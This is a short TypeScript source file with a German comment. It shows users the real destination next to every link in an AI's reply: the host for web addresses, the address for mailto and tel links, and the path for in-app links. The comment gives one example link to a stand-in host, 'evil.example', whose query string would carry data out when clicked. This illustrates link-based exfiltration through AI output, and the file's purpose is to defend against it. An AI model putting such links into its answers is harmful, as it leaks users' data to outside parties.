/**
 * Wohin ein Link der KI führt - als kurzer Text neben dem Link (KI 1.0).
 *
 * Die Antwort der KI ist fremder Text: `[Ihre Rechnung](https://evil.example/?d=…)` sähe sonst aus
 * wie ein harmloser Verweis, und ein Klick trüge, was in der Adresse steht, nach außen. Darum steht
 * das Ziel immer daneben: bei Webadressen der Host, wie der Browser ihn auflöst (Punycode statt
 * ähnlich aussehender Zeichen, ohne `nutzer@` davor), bei `mailto:`/`tel:` die Adresse, bei Pfaden
 * der App der Pfad. Erwartet eine Adresse, die schon durch `safeHref` ging.
 */
const MAX = 60;

function short(text: string): string {
  return text.length > MAX ? `${text.slice(0, MAX - 1)}…` : text;
}

export function linkTarget(href: string): string {
  if (href.startsWith('/')) return short(href.split(/[?#]/)[0]);
  let url: URL;
  try {
    url = new URL(href);
  } catch {
    return '';
  }
  if (url.protocol === 'mailto:' || url.protocol === 'tel:') {
    let address = url.pathname;
    try {
      address = decodeURIComponent(address);
    } catch {
      // kaputt kodiert - so, wie es dasteht
    }
    return short(address);
  }
  return url.host;
}
